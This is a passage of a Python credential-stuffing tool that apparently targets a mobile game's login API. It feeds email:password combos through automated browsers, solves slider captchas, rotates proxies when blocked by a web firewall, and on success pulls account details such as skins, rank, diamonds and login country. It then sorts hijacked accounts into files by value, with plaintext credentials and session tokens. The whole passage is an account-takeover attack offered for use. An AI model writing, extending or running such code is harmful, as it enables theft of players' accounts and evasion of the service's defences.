            "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
    except Exception:
        still = False
    if not still:
        try:
            has_acw = any("acw" in ck["name"].lower() for ck in await ctx.cookies())
            if has_acw:
                inc_stat("waf_solved", 1)
                return True
        except Exception:
            pass
    return False


async def _safe_close(obj):
    if obj is None:
        return
    try:
        await obj.close()
    except Exception:
        pass


async def _launch_browser_locked(headless: bool):
    async with _BROWSER_LOCK:
        last_err = None
        for attempt in range(BROWSER_LAUNCH_RETRIES):
            try:
                b = await launch_async(headless=headless, humanize=True)
                if b is not None:
                    return b
            except Exception as e:
                last_err = e
                await asyncio.sleep(0.6 * (attempt + 1))
    raise RuntimeError(f"Failed to launch browser after retries: {last_err}")


async def warm_context(page, ctx, wid=0, dashboard=None):
    if page is None or page.is_closed():
        return False
    try:
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=25000)
    except Exception as e:
        if dashboard:
            dashboard.add_log(f"[W{wid}] Warmup nav notice: {str(e)[:50]}", "dim")
        return False
    await asyncio.sleep(random.uniform(0.25, 0.45))
    try:
        await page.evaluate(
            f"()=>{{fetch('{API_URL}',{{method:'POST',credentials:'include',"
            f"headers:{json.dumps(FETCH_HEADERS)},body:{json.dumps(_dummy_payload())}}}).catch(()=>{{}})}}")
    except Exception:
        pass
    try:
        await page.wait_for_selector("#aliyunCaptcha-sliding-slider", timeout=3000)
        await solve_waf(page, ctx)
    except Exception:
        pass
    return True


async def reset_session(page, ctx, wid=0, dashboard=None):
    try:
        if page is not None and not page.is_closed():
            await page.evaluate(
                "()=>{try{if(window.__loginAbort)window.__loginAbort.abort()}catch(e){};"
                "try{delete window.__loginPromise;delete window.__loginAbort;"
                "localStorage.clear();sessionStorage.clear()}catch(e){}}")
    except Exception:
        pass
    try:
        if ctx is not None:
            await ctx.clear_cookies()
    except Exception:
        pass
    return await warm_context(page, ctx, wid, dashboard)


async def _build_context_and_page(browser, wid, proxy=None, dashboard=None):
    ctx_kwargs = {"has_touch": True, "ignore_https_errors": True}
    if proxy:
        ctx_kwargs["proxy"] = proxy
    ctx = await browser.new_context(**ctx_kwargs)
    page = None
    try:
        page = await ctx.new_page()
        page.set_default_timeout(15000)
        warmed = await warm_context(page, ctx, wid, dashboard)
        if not warmed:
            await asyncio.sleep(0.7)
            warmed = await warm_context(page, ctx, wid, dashboard)
        return ctx, page, warmed
    except Exception:
        await _safe_close(page)
        await _safe_close(ctx)
        raise


# ============================================================================
#  BATCH COORDINATOR
# ============================================================================
class BatchTabCoordinator:
    def __init__(self, total_workers: int, dashboard=None):
        self.total_workers = max(1, total_workers)
        self.dashboard = dashboard
        self._epoch = 0
        self._lock = asyncio.Lock()
        self._all_arrived = asyncio.Event()
        self._pending = set()
        self._closing = False
        self._active_pages = {}
        self._active_contexts = {}
        self._active_browsers = {}
        self._owned_browsers = set()
        self._worker_proxies = {}

    def register_slot(self, wid, browser, ctx, page, proxy=None, owned=False):
        self._active_browsers[wid] = browser
        self._active_contexts[wid] = ctx
        self._active_pages[wid] = page
        if owned and browser is not None:
            self._owned_browsers.add(browser)
        if proxy is not None:
            self._worker_proxies[wid] = proxy

    def set_proxy(self, wid, proxy):
        self._worker_proxies[wid] = proxy

    async def arrange_tabs(self):
        for wid in sorted(self._active_pages.keys()):
            pg = self._active_pages.get(wid)
            if pg is not None and not pg.is_closed():
                try: await pg.bring_to_front()
                except Exception: pass
                await asyncio.sleep(0.03)

    async def close_all_managed(self, initial_browser=None):
        self._closing = True
        pages = list(self._active_pages.values())
        contexts = list(self._active_contexts.values())
        browsers = set(self._owned_browsers) | set(self._active_browsers.values())
        self._active_pages.clear()
        self._active_contexts.clear()
        self._active_browsers.clear()
        self._owned_browsers.clear()
        for pg in pages: await _safe_close(pg)
        for cx in contexts: await _safe_close(cx)
        for br in browsers:
            if br is not None and br is not initial_browser:
                await _safe_close(br)

    async def sync_batch_reset(self, wid, old_browser, initial_browser,
                                old_ctx, old_page, proxy, reason):
        if proxy is not None:
            self._worker_proxies[wid] = proxy

        async with self._lock:
            if self._closing:
                return await self._rebuild_private(
                    wid, old_browser, initial_browser, old_ctx, old_page, proxy, reason)
            epoch_at_arrival = self._epoch
            self._pending.add(wid)
            if len(self._pending) >= self.total_workers:
                self._all_arrived.set()
            else:
                self._all_arrived.clear()

        if len(self._pending) < self.total_workers:
            try:
                await self._all_arrived.wait()
            except asyncio.CancelledError:
                async with self._lock:
                    self._pending.discard(wid)
                    if len(self._pending) >= self.total_workers:
                        self._all_arrived.set()
                raise

        async with self._lock:
            if epoch_at_arrival != self._epoch:
                new_slot = (self._active_browsers.get(wid),
                            self._active_contexts.get(wid),
                            self._active_pages.get(wid))
                if new_slot[1] is not None and new_slot[1] is not old_ctx:
                    self._pending.discard(wid)
                    if not self._pending:
                        self._all_arrived.clear()
                    return new_slot[0], new_slot[1], new_slot[2], True
            self._epoch += 1
            self._pending.clear()
            self._all_arrived.clear()

            pending_snapshot = list(range(self.total_workers))
            proxy_snapshot = {pw: self._worker_proxies.get(pw) for pw in pending_snapshot}
            proxy_snapshot[wid] = proxy if proxy is not None else proxy_snapshot.get(wid)

            if self.dashboard:
                self.dashboard.add_log(
                    f"Batch reset ({reason}) — rebuilding {self.total_workers} tab(s), bby shitt...", "cyan")

            pages_to_close = [self._active_pages.get(pw) for pw in pending_snapshot]
            pages_to_close.append(old_page)
            contexts_to_close = [self._active_contexts.get(pw) for pw in pending_snapshot]
            contexts_to_close.append(old_ctx)
            browsers_to_close = set()
            for pw in pending_snapshot:
                b = self._active_browsers.get(pw)
                if b is not None and b is not initial_browser:
                    browsers_to_close.add(b)
            if old_browser is not None and old_browser is not initial_browser:
                browsers_to_close.add(old_browser)

            for pg in pages_to_close: await _safe_close(pg)
            for cx in contexts_to_close: await _safe_close(cx)

            async with _BROWSER_LOCK:
                for b in browsers_to_close:
                    self._owned_browsers.discard(b)
                    await _safe_close(b)

                new_browser = None
                last_err = None
                for attempt in range(BROWSER_LAUNCH_RETRIES):
                    try:
                        new_browser = await launch_async(headless=HEADLESS, humanize=True)
                        if new_browser is not None:
                            self._owned_browsers.add(new_browser)
                            break
                    except Exception as e:
                        last_err = e
                        await asyncio.sleep(0.6 * (attempt + 1))
                if new_browser is None:
                    raise RuntimeError(f"Batch reset browser relaunch failed: {last_err}")

            rebuilt = {}
            try:
                for pw in pending_snapshot:
                    p_use = proxy_snapshot.get(pw)
                    new_ctx, new_page, warmed = await _build_context_and_page(
                        new_browser, pw, proxy=p_use, dashboard=self.dashboard)
                    self.register_slot(pw, new_browser, new_ctx, new_page, proxy=p_use, owned=True)
                    rebuilt[pw] = (new_browser, new_ctx, new_page, warmed)
                await self.arrange_tabs()
                inc_stat("browser_resets", len(pending_snapshot))
            finally:
                self._all_arrived.clear()

            if wid in rebuilt:
                return rebuilt[wid]
            p_fallback = proxy if proxy is not None else self._worker_proxies.get(wid)
            fb_ctx, fb_page, fb_warmed = await _build_context_and_page(
                new_browser, wid, proxy=p_fallback, dashboard=self.dashboard)
            self.register_slot(wid, new_browser, fb_ctx, fb_page, proxy=p_fallback, owned=True)
            return new_browser, fb_ctx, fb_page, fb_warmed

    async def _rebuild_private(self, wid, old_browser, initial_browser,
                                old_ctx, old_page, proxy, reason):
        await _safe_close(old_page)
        await _safe_close(old_ctx)
        async with _BROWSER_LOCK:
            if old_browser is not None and old_browser is not initial_browser:
                await _safe_close(old_browser)
            new_browser = await _launch_browser_locked(HEADLESS)
        ctx, page, warmed = await _build_context_and_page(
            new_browser, wid, proxy=proxy, dashboard=self.dashboard)
        self.register_slot(wid, new_browser, ctx, page, proxy=proxy, owned=True)
        inc_stat("browser_resets", 1)
        return new_browser, ctx, page, warmed


async def _recreate_worker_browser(old_browser, initial_browser, old_ctx, old_page,
                                    wid, proxy=None, reason="batch_reset",
                                    coordinator=None, dashboard=None):
    if coordinator is not None:
        return await coordinator.sync_batch_reset(
            wid, old_browser, initial_browser, old_ctx, old_page, proxy, reason)
    await _safe_close(old_page)
    await _safe_close(old_ctx)
    async with _BROWSER_LOCK:
        if old_browser is not None and old_browser is not initial_browser:
            await _safe_close(old_browser)
        new_browser = None
        last_err = None
        for attempt in range(BROWSER_LAUNCH_RETRIES):
            try:
                new_browser = await launch_async(headless=HEADLESS, humanize=True)
                if new_browser is not None:
                    break
            except Exception as e:
                last_err = e
                await asyncio.sleep(0.6 * (attempt + 1))
        if new_browser is None:
            raise RuntimeError(f"w{wid} browser relaunch failed: {last_err}")
    new_ctx, new_page, warmed = await _build_context_and_page(
        new_browser, wid, proxy=proxy, dashboard=dashboard)
    inc_stat("browser_resets", 1)
    return new_browser, new_ctx, new_page, warmed


# ============================================================================
#  LOGIN
# ============================================================================
async def do_login(page, ctx, email, password, wid=0, dashboard=None):
    if page is None or page.is_closed():
        return ("waf", {"message": "page_closed"})

    body = _make_payload(email, password)
    headers_js = json.dumps(FETCH_HEADERS)
    timeout_ms = int(DO_LOGIN_TIMEOUT * 1000)

    promise_js = (
        f"(()=>{{try{{if(window.__loginAbort)window.__loginAbort.abort()}}catch(e){{}};"
        f"const ctl=new AbortController();window.__loginAbort=ctl;"
        f"const tm=setTimeout(()=>{{try{{ctl.abort()}}catch(e){{}}}},{timeout_ms});"
        f"window.__loginPromise=fetch('{API_URL}',{{method:'POST',credentials:'include',"
        f"headers:{headers_js},body:{json.dumps(body)},signal:ctl.signal}})"
        f".then(r=>r.text())"
        f".catch(e=>'FETCH_ERR:'+((e&&e.name==='AbortError')?'timeout_abort':(e&&e.message||e)))"
        f".finally(()=>clearTimeout(tm))}})()"
    )

    try:
        await page.evaluate(promise_js)
    except Exception as e:
        msg = str(e).lower()
        if "closed" in msg or "target" in msg or "destroyed" in msg:
            return ("waf", {"message": "page_closed"})
        return ("waf", {"message": "eval_inject_err"})

    txt = ""
    drag_attempt = 0

    try:
        for _poll in range(36):
            if page.is_closed():
                return ("waf", {"message": "page_closed"})
            try:
                has_slider = await page.evaluate(
                    "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                if has_slider:
                    drag_attempt += 1
                    if drag_attempt <= 3:
                        if dashboard:
                            dashboard.add_log(
                                f"[W{wid}] Solving slider ({drag_attempt}/3) on {email} bby", "yellow")
                        await solve_waf(page, ctx)
                        await asyncio.sleep(0.6)
                        continue
                    else:
                        if dashboard:
                            dashboard.add_log(
                                f"[W{wid}] Slider retries exhausted, resetting session...", "cyan")
                        await reset_session(page, ctx, wid, dashboard)
                        try: await page.evaluate(promise_js)
                        except Exception: pass
                        drag_attempt = 0
                        continue
            except Exception as e:
                msg = str(e).lower()
                if "closed" in msg or "target" in msg or "destroyed" in msg:
                    return ("waf", {"message": "page_closed"})
            try:
                res = await page.evaluate("""async()=>{
                    if(!window.__loginPromise) return '__PENDING__';
                    const timeout = new Promise(r=>setTimeout(()=>r('__PENDING__'),120));
                    return await Promise.race([window.__loginPromise, timeout]);
                }""")
                if res and res != "__PENDING__":
                    txt = res; break
            except Exception as e:
                msg = str(e).lower()
                if "closed" in msg or "target" in msg or "destroyed" in msg:
                    return ("waf", {"message": "page_closed"})
            await asyncio.sleep(0.35)
    finally:
        try:
            if not page.is_closed():
                await page.evaluate(
                    "()=>{try{if(window.__loginAbort)window.__loginAbort.abort()}catch(e){};"
                    "try{delete window.__loginPromise;delete window.__loginAbort}catch(e){}}")
        except Exception:
            pass

    if not txt:
        return ("waf", {"message": "timeout_poll"})
    if txt.startswith("FETCH_ERR"):
        return ("waf", {"message": txt[:60]})
    return classify(txt)


# ============================================================================
#  INFO FETCHING
# ============================================================================
def fetch_info(guid, sess, dm, role_id="", dashboard=None):
    guid_s = str(guid or "").strip()
    sess_s = str(sess or "").strip()
    role_s = str(role_id or "").strip()

    if guid_s and sess_s and dm and get_player_info:
        try:
            g_int = int(guid_s)
            if g_int > 0:
                res = get_player_info(g_int, sess_s, dm, max_device_retries=4)
                if isinstance(res, dict) and res.get("status") == "success":
                    return res
        except Exception as e:
            if dashboard:
                dashboard.add_log(f"get_player_info err: {type(e).__name__}: {str(e)[:40]}", "red")

    target = role_s or guid_s
    if target and lookup_player_data:
        try:
            res = lookup_player_data(target)
            if isinstance(res, dict) and res.get("status") == "success":
                return res
        except Exception as e:
            if dashboard:
                dashboard.add_log(f"lookup err: {type(e).__name__}: {str(e)[:40]}", "red")
    return None


def _has_val(v):
    return v not in (None, "", "N/A", "Unknown")


TIER_ORDER = ["Supreme Skins", "Grand Skins", "Exquisite Skins",
              "Deluxe Skins", "Exceptional Skins", "Common Skins"]


def _extract_info_fields(info):
    empty_breakdown = {**{t: 0 for t in TIER_ORDER}, "Total Skins": 0}
    if not isinstance(info, dict) or info.get("status") != "success":
        return {"v2l": "No", "bi": {}, "gi": {}, "ci": {}, "si": {}, "li": {},
                "ei": {}, "bindings": "", "breakdown": empty_breakdown,
                "tier_vec": [0, 0, 0, 0, 0, 0]}

    if isinstance(info.get("data"), dict):
        d = info["data"]
        si = d.get("security_info") or {}
        bi = dict(d.get("basic_info") or {})
        gi = dict(d.get("game_info") or {})
        ci = dict(d.get("collector_info") or {})
        skin_info = d.get("skin_info") or {}
        li = dict(d.get("location_info") or {})
        ei = dict(d.get("extra_info") or {})
        breakdown = dict(skin_info.get("skin_breakdown") or {})

        for k in list(breakdown.keys()):
            base = k.replace(" Skins", "")
            target = base + " Skins"
            if target in TIER_ORDER and target not in breakdown:
                breakdown[target] = breakdown.pop(k)

        tier_vec = [int(breakdown.get(t, 0) or 0) for t in TIER_ORDER]
        for t, v in zip(TIER_ORDER, tier_vec):
            breakdown[t] = v
        breakdown["Total Skins"] = sum(tier_vec)

        bi["skin_count"] = breakdown["Total Skins"]

        if not ei.get("win_rate"):
            wc, tb = ei.get("win_count"), ei.get("total_battles")
            try:
                if wc is not None and tb and float(tb) > 0:
                    ei["win_rate"] = f"{(float(wc) / float(tb) * 100):.1f}%"
            except Exception:
                pass

        v2l = si.get("v2l_status") or info.get("v2l_status") or "No"
        bindings = si.get("bindings") or ""
        return {"v2l": v2l, "bi": bi, "gi": gi, "ci": ci, "si": si, "li": li,
                "ei": ei, "bindings": bindings, "breakdown": breakdown,
                "tier_vec": tier_vec}

    pd = info.get("player_data") if isinstance(info.get("player_data"), dict) else {}
    sb = dict(pd.get("skin_breakdown") or {})
    tier_vec = [int(sb.get(t, 0) or 0) for t in TIER_ORDER]
    return {
        "v2l": info.get("v2l_status") or "No",
        "bi": {"player_id": pd.get("player_id"), "server": pd.get("server"),
               "nickname": pd.get("nickname"), "level": pd.get("level"),
               "hero_count": pd.get("hero_count"),
               "skin_count": sb.get("Total Skins") or sum(tier_vec) or pd.get("skin")},
        "gi": {"current_rank": pd.get("current_rank"), "high_rank": pd.get("high_rank"),
               "achievement_points": pd.get("achievement_points"),
               "squad": pd.get("squad"),
               "hero_history": pd.get("hero_history") or [],
               "matches": pd.get("matches")},
        "ci": {"collector_rank": pd.get("collector_rank"),
               "collector_point": pd.get("collector_point"),
               "collector_tier": pd.get("collector_tier")},
        "si": {},
        "li": {"location": pd.get("location"), "last_login": pd.get("last_login"),
               "last_login_country": pd.get("last_login_country"),
               "create_account_country": pd.get("create_account_country")},
        "ei": {"creation_date": pd.get("account_created"),
               "starlight_user": pd.get("starlight_user"),
               "win_rate": pd.get("win_rate")},
        "bindings": "", "breakdown": sb, "tier_vec": tier_vec,
    }


def format_account_summary(email, pw, guid, sess, info):
    ext = _extract_info_fields(info)
    bi, gi, ci, ei = ext["bi"], ext["gi"], ext["ci"], ext["ei"]
    tv = ext["tier_vec"]

    lines = [
        f"Login: {email}:{pw}",
        f"  GUID: {guid or 'Unknown'}",
        f"  Session: {sess or 'Unknown'}",
    ]
    if not info or info.get("status") != "success" or not bi:
        lines.append("  Info: Not available")
        lines.append(f"  Collection Tier: {tv[0]} {tv[1]} {tv[2]} {tv[3]} {tv[4]} {tv[5]}")
        return "\n".join(lines)

    if _has_val(bi.get("nickname")): lines.append(f"  Nickname: {bi.get('nickname')}")
    if _has_val(bi.get("level")):    lines.append(f"  Level: {bi.get('level')}")
    if _has_val(bi.get("hero_count")): lines.append(f"  Heroes: {bi.get('hero_count')}")
    lines.append(f"  Skins: {ext['breakdown'].get('Total Skins', 0)}")
    lines.append(f"  Collection Tier: {tv[0]} {tv[1]} {tv[2]} {tv[3]} {tv[4]} {tv[5]}")
    if _has_val(gi.get("current_rank")): lines.append(f"  Rank: {gi.get('current_rank')}")
    if _has_val(gi.get("high_rank")):    lines.append(f"  High Rank: {gi.get('high_rank')}")

    collector_tier = ci.get("collector_tier") if _has_val(ci.get("collector_tier")) else "No Tier"
    lines.append(f"  Collector: {collector_tier}")
    if ci.get("collector_point") is not None and str(ci.get("collector_point")) != "":
        lines.append(f"  Collector Pts: {ci.get('collector_point')}")

    lines.append(f"  Starlight: {ei.get('starlight_user') if _has_val(ei.get('starlight_user')) else 'No'}")
    if gi.get("matches") is not None and str(gi.get("matches")) != "":
        lines.append(f"  Matches: {gi.get('matches')}")
    if _has_val(ei.get("win_rate")):
        lines.append(f"  Win Rate: {ei.get('win_rate')}")
    return "\n".join(lines)


def format_full_info(email, pw, guid, sess, info):
    lines = [f"Login: {email}:{pw}"]
    IN, SUB, SUB2 = "      ", "          ", "              "
    ext = _extract_info_fields(info)
    if ext["v2l"]:
        lines.append(f"{IN}V2L: {ext['v2l']}")
    lines.append(f"{IN}Status: Valid")
    if guid: lines.append(f"{SUB}GUID: {guid}")
    if sess: lines.append(f"{SUB}Session: {sess}")

    if not info or info.get("status") != "success":
        lines.append(f"{SUB}(no full info available)")
        return "\n".join(lines)

    bi, gi, ci, li, ei = ext["bi"], ext["gi"], ext["ci"], ext["li"], ext["ei"]
    breakdown = ext["breakdown"]; tier_vec = ext["tier_vec"]

    def add(name, value, indent=SUB):
        if value in (None, "", 0, "0", 0.0, "N/A", "Unknown"):
            return
        lines.append(f"{indent}{name}: {value}")

    lines.append(f"{IN}Player Info =>")
    add("ID", bi.get("player_id")); add("Server", bi.get("server"))
    add("Nickname", bi.get("nickname")); add("Level", bi.get("level"))
    add("Current Heroes", bi.get("hero_count"))
    add("Skins", breakdown.get("Total Skins") or sum(tier_vec))

    lines.append(f"{SUB2}Supreme Skins: {tier_vec[0]}")
    lines.append(f"{SUB2}Grand Skins: {tier_vec[1]}")
    lines.append(f"{SUB2}Exquisite Skins: {tier_vec[2]}")
    lines.append(f"{SUB2}Deluxe Skins: {tier_vec[3]}")
    lines.append(f"{SUB2}Exceptional Skins: {tier_vec[4]}")
    lines.append(f"{SUB2}Common Skins: {tier_vec[5]}")
    lines.append(f"{SUB2}Collection Tier: {tier_vec[0]} {tier_vec[1]} {tier_vec[2]} {tier_vec[3]} {tier_vec[4]} {tier_vec[5]}")

    add("Location", li.get("location")); add("Last Login", li.get("last_login"))
    add("Last Login Country", li.get("last_login_country"))
    add("Create Account Country", li.get("create_account_country"))
    add("Created", ei.get("creation_date"))
    add("Current Rank", gi.get("current_rank")); add("High Rank", gi.get("high_rank"))
    add("Achievement Points", gi.get("achievement_points"))
    add("Collector Rank", ci.get("collector_rank"))
    add("Collector Points", ci.get("collector_point"))
    add("Collector Tier", ci.get("collector_tier"))
    add("Squad", gi.get("squad")); add("Squad ID", gi.get("squad_id"))
    add("Squad Motto", ei.get("squad_motto"))
    add("Matches", gi.get("matches")); add("Wins", ei.get("win_count"))
    add("Win Rate", ei.get("win_rate")); add("Total Battles", ei.get("total_battles"))
    add("Battle Points", ei.get("battle_points")); add("Diamonds", ei.get("diamonds"))
    add("Starlight", ei.get("starlight_user"))
    add("Starlight Count", ei.get("starlight_count"))
    add("MCL Champion Wins", ei.get("mcl_champion_wins"))
    add("Rating", ei.get("rating_score")); add("Followers", ei.get("followers"))
    add("Popularity", ei.get("popularity")); add("Likes", ei.get("likes"))
    add("Credits", ei.get("credits_score")); add("Affinity", ei.get("affinity"))
    add("Restriction", ei.get("restriction_flags")); add("Bindings", ext["bindings"])
    add("Emblems", ei.get("emblem_levels")); add("Latest Skin", ei.get("latest_skin_id"))
    add("Latest Skin Tier", ei.get("latest_skin_tier"))
    add("Latest Skin Date", ei.get("latest_skin_date"))
    add("Last Heroes Purchase", ei.get("last_heroes_purchase"))
    hero_hist = gi.get("hero_history") or []
    if hero_hist and hero_hist != ["Private / Not Available"]:
        add("Hero History (Latest 5)", ", ".join(str(x) for x in hero_hist[:5]))
    add("Skin History", ei.get("skin_history"))
    return "\n".join(lines)


def _save_locked(path, content):
    with _FILE_LOCK:
        parent = os.path.dirname(os.path.abspath(path))
        if parent: os.makedirs(parent, exist_ok=True)
        with open(path, "a", encoding="utf-8", errors="replace") as f:
            f.write(content.rstrip("\r\n") + "\n\n")
            f.flush()
            try: os.fsync(f.fileno())
            except Exception: pass


def write_line_locked(fname, line):
    with _FILE_LOCK:
        os.makedirs(OUTPUT_DIR, exist_ok=True)
        with open(os.path.join(OUTPUT_DIR, fname), "a",
                  encoding="utf-8", errors="replace") as f:
            f.write(line + "\n"); f.flush()


def save_result_files(email, password, guid, sess, info):
    try:
        ext = _extract_info_fields(info)
        gi, ci = ext["gi"], ext["ci"]
        rank_str = gi.get("current_rank") or "Unknown"
        collector_str = ci.get("collector_tier") or "No Tier"
        tier_vec = ext["tier_vec"]
        tier_name = _tier_name_from_label(collector_str)

        summary = format_account_summary(email, password, guid, sess, info)
        _save_locked(os.path.join(OUTPUT_DIR, "valid.txt"), summary)
        detailed = format_full_info(email, password, guid, sess, info)
        _save_locked(os.path.join(OUTPUT_DIR, "valid_detailed.txt"), detailed)

        if rank_str and rank_str != "Unknown":
            safe_rank = ("".join(c for c in str(rank_str).split()[0]
                                 if c.isalnum() or c in "_-") or "Unknown")
            _save_locked(os.path.join(OUTPUT_DIR, "Ranks", f"{safe_rank}.txt"), summary)

        _save_locked(os.path.join(OUTPUT_DIR, "Collection Tier", f"{tier_name}.txt"), summary)

        if collector_str and collector_str != "No Tier":
            safe_col = ("".join(c for c in str(collector_str).split()[0]
                                if c.isalnum() or c in "_-") or "None")
            _save_locked(os.path.join(OUTPUT_DIR, "Collectors", f"{safe_col}.txt"), summary)

        inc_collection(tier_name)
        return (f"SAVED: {email} | Tier:{tier_vec[0]} {tier_vec[1]} {tier_vec[2]} "
                f"{tier_vec[3]} {tier_vec[4]} {tier_vec[5]} | Bucket:{tier_name}")
    except Exception as e:
        return f"SAVE ERROR: {str(e)[:40]}"


# ============================================================================
#  WORKERS
# ============================================================================
async def login_worker(wid, combo_q, info_q, initial_browser, dashboard,
                       active_login_workers, proxy=None, rotator=None, coordinator=None):
    browser = initial_browser
    ctx = None
    page = None
    batch_count = 0
    consecutive_proxy_fails = 0
    current_proxy = proxy

    try:
        if PROXY_ENABLED and rotator:
            current_proxy = current_proxy or rotator.next_proxy()
            if not current_proxy:
                dashboard.add_log(f"[W{wid}] No proxy available", "red")
                return

        ctx, page, warmed = await _build_context_and_page(
            browser, wid, proxy=current_proxy, dashboard=dashboard)
        if coordinator is not None:
            coordinator.register_slot(wid, browser, ctx, page,
                                       proxy=current_proxy, owned=False)

        if not warmed and PROXY_ENABLED and rotator:
            rotator.mark_bad(current_proxy)
            current_proxy = rotator.next_proxy(current_proxy)
            if coordinator is not None:
                coordinator.set_proxy(wid, current_proxy)
            await _safe_close(page); await _safe_close(ctx)
            ctx, page, warmed = await _build_context_and_page(
                browser, wid, proxy=current_proxy, dashboard=dashboard)
            if coordinator is not None:
                coordinator.register_slot(wid, browser, ctx, page,
                                           proxy=current_proxy, owned=False)

        while True:
            item = await combo_q.get()
            if item is None:
                combo_q.task_done(); break

            email, password = item
            try:
                if BATCH_RESET_ACCOUNTS > 0 and batch_count >= BATCH_RESET_ACCOUNTS:
                    if PROXY_ENABLED and rotator:
                        current_proxy = rotator.next_proxy(current_proxy)
                        if coordinator is not None:
                            coordinator.set_proxy(wid, current_proxy)
                    browser, ctx, page, _ = await _recreate_worker_browser(
                        browser, initial_browser, ctx, page, wid,
                        proxy=current_proxy,
                        reason=f"{BATCH_RESET_ACCOUNTS} accounts",
                        coordinator=coordinator, dashboard=dashboard)
                    batch_count = 0

                status, data = "waf", {}
                had_waf = False

                for rtry in range(1, MAX_RETRIES + 1):
                    try:
                        status, data = await asyncio.wait_for(
                            do_login(page, ctx, email, password, wid=wid, dashboard=dashboard),
                            timeout=DO_LOGIN_TIMEOUT)
                    except asyncio.TimeoutError:
                        status, data = "waf", {"message": "do_login_hard_timeout"}

                    if status in ("valid", "2fa", "invalid"):
                        consecutive_proxy_fails = 0
                        break

                    had_waf = True
                    msg = str(data.get("message", "")) if isinstance(data, dict) else ""

                    is_page_dead = ("page_closed" in msg or "do_login_hard_timeout" in msg
                                     or "target" in msg or "destroyed" in msg)
                    if is_page_dead:
                        browser, ctx, page, _ = await _recreate_worker_browser(
                            browser, initial_browser, ctx, page, wid,
                            proxy=current_proxy, reason=msg,
                            coordinator=coordinator, dashboard=dashboard)
                        batch_count = 0
                    elif ("waf_html" in msg or "timeout_poll" in msg
                          or "fetch_err" in msg.lower()):
                        if PROXY_ENABLED and rotator:
                            consecutive_proxy_fails += 1
                            if consecutive_proxy_fails >= PROXY_FAIL_ROTATE_THRESHOLD:
                                rotator.mark_bad(current_proxy)
                                current_proxy = rotator.next_proxy(current_proxy)
                                if coordinator is not None:
                                    coordinator.set_proxy(wid, current_proxy)
                                consecutive_proxy_fails = 0
                                browser, ctx, page, _ = await _recreate_worker_browser(
                                    browser, initial_browser, ctx, page, wid,
                                    proxy=current_proxy, reason="proxy rotation",
                                    coordinator=coordinator, dashboard=dashboard)
                                batch_count = 0
                                continue
                        await reset_session(page, ctx, wid, dashboard)
                    else:
                        await reset_session(page, ctx, wid, dashboard)

                    if rtry < MAX_RETRIES:
                        await asyncio.sleep(RETRY_PAUSE + random.uniform(0.05, 0.2))

                batch_count += 1
                inc_stat("checked", 1)

                if status == "valid":
                    inc_stat("valid", 1)
                    guid = str((data or {}).get("guid") or "")
                    sess = str((data or {}).get("session") or "")
                    role_id = str((data or {}).get("app_role_id") or "")
                    suffix = " (recovered WAF)" if had_waf else ""
                    dashboard.add_log(f"[W{wid}] VALID: {email}{suffix} bby shitt", "bold green")
                    await info_q.put((email, password, guid, sess, role_id))
                elif status == "2fa":
                    inc_stat("2fa", 1)
                    dashboard.add_log(f"[W{wid}] 2FA: {email}", "bold purple")
                    write_line_locked("2fa.txt", f"{email}:{password}")
                elif status == "invalid":
                    inc_stat("invalid", 1)
                    dashboard.add_log(f"[W{wid}] INVALID: {email}", "red")
                    write_line_locked("invalid.txt", f"{email}:{password}")
                elif status == "waf":
                    inc_stat("waf", 1)
                    msg = str((data or {}).get("message") or "waf_after_retries")
                    dashboard.add_log(f"[W{wid}] WAF: {email} ({msg[:35]})", "yellow")
                    write_line_locked("errors.txt", f"{email}:{password} | WAF: {msg}")
                else:
                    inc_stat("error", 1)
                    msg = str((data or {}).get("message") or "unknown")
                    dashboard.add_log(f"[W{wid}] ERROR: {email} ({msg[:35]})", "yellow")
                    write_line_locked("errors.txt", f"{email}:{password} | {msg}")

                await asyncio.sleep(random.uniform(0.05, 0.2))
            finally:
                combo_q.task_done()
    except asyncio.CancelledError:
        raise
    except Exception as e:
        dashboard.add_log(f"[W{wid}] Worker recovered: {type(e).__name__}: {str(e)[:45]}", "red")
    finally:
        await _safe_close(page)
        await _safe_close(ctx)
        if (browser is not None and browser is not initial_browser
                and (coordinator is None or browser not in coordinator._owned_browsers)):
            await _safe_close(browser)
        with _STATS_LOCK:
            active_login_workers[0] = max(0, active_login_workers[0] - 1)


async def info_worker(wid, info_q, combo_q, dashboard, executor, dm, active_login_workers):
    loop = asyncio.get_running_loop()
    while True:
        try:
            email, password, guid, sess, role_id = info_q.get_nowait()
        except asyncio.QueueEmpty:
            with _STATS_LOCK:
                still_active = active_login_workers[0] > 0
            if not still_active and combo_q.empty() and info_q.empty():
                break
            await asyncio.sleep(0.2)
            continue

        try:
            dashboard.add_log(f"Fetching Info: {email} (GUID:{guid})", "cyan")
            info = None
            fail_reason = "no_info_response"
            try:
                info = await asyncio.wait_for(
                    loop.run_in_executor(executor, fetch_info, guid, sess, dm, role_id, dashboard),
                    timeout=INFO_FETCH_TIMEOUT)
            except asyncio.TimeoutError:
                fail_reason = f"timeout_{int(INFO_FETCH_TIMEOUT)}s"
                dashboard.add_log(f"Info timeout: {email}", "yellow")
            except Exception as e:
                fail_reason = f"err:{str(e)[:30]}"
                dashboard.add_log(f"Info error ({email}): {str(e)[:35]}", "red")

            if info and info.get("status") == "success":
                ext = _extract_info_fields(info)
                bi = ext["bi"]; gi = ext["gi"]
                skins_val = ext["breakdown"].get("Total Skins") or sum(ext["tier_vec"]) or bi.get("skin_count", "?")
                dashboard.add_hit(
                    email, bi.get("player_id", "?"), bi.get("level", "?"),
                    skins_val, gi.get("current_rank", "?"),
                    tier_vec=ext["tier_vec"])
                dashboard.add_log(
                    f"Info OK: {email} | Tier: {' '.join(map(str, ext['tier_vec']))}",
                    "green")

            save_msg = save_result_files(email, password, guid, sess, info)
            dashboard.add_log(save_msg, "bold green" if "SAVED" in save_msg else "red")
        finally:
            info_q.task_done()


# ============================================================================
#  CLI
# ============================================================================
def _ask(label, default=""):
    d = f" [dim][{default}][/dim]" if default else ""
    try:
        v = console.input(f"[cyan]❯[/cyan] {label}{d} : ").strip().strip('"').strip("'")
    except EOFError:
        v = ""
    return v or default


def _ask_int(label, default, min_val=1, max_val=999999):
    raw = _ask(label, str(default))
    try: return max(min_val, min(int(raw), max_val))
    except Exception: return default


def _ask_yn(label, default="y"):
    while True:
        try:
            r = console.input(f"[cyan]❯[/cyan] {label} [dim](y/n)[/dim] : ").strip().lower()
        except EOFError:
            r = ""
        if r in ("y", "yes", "n", "no", ""):
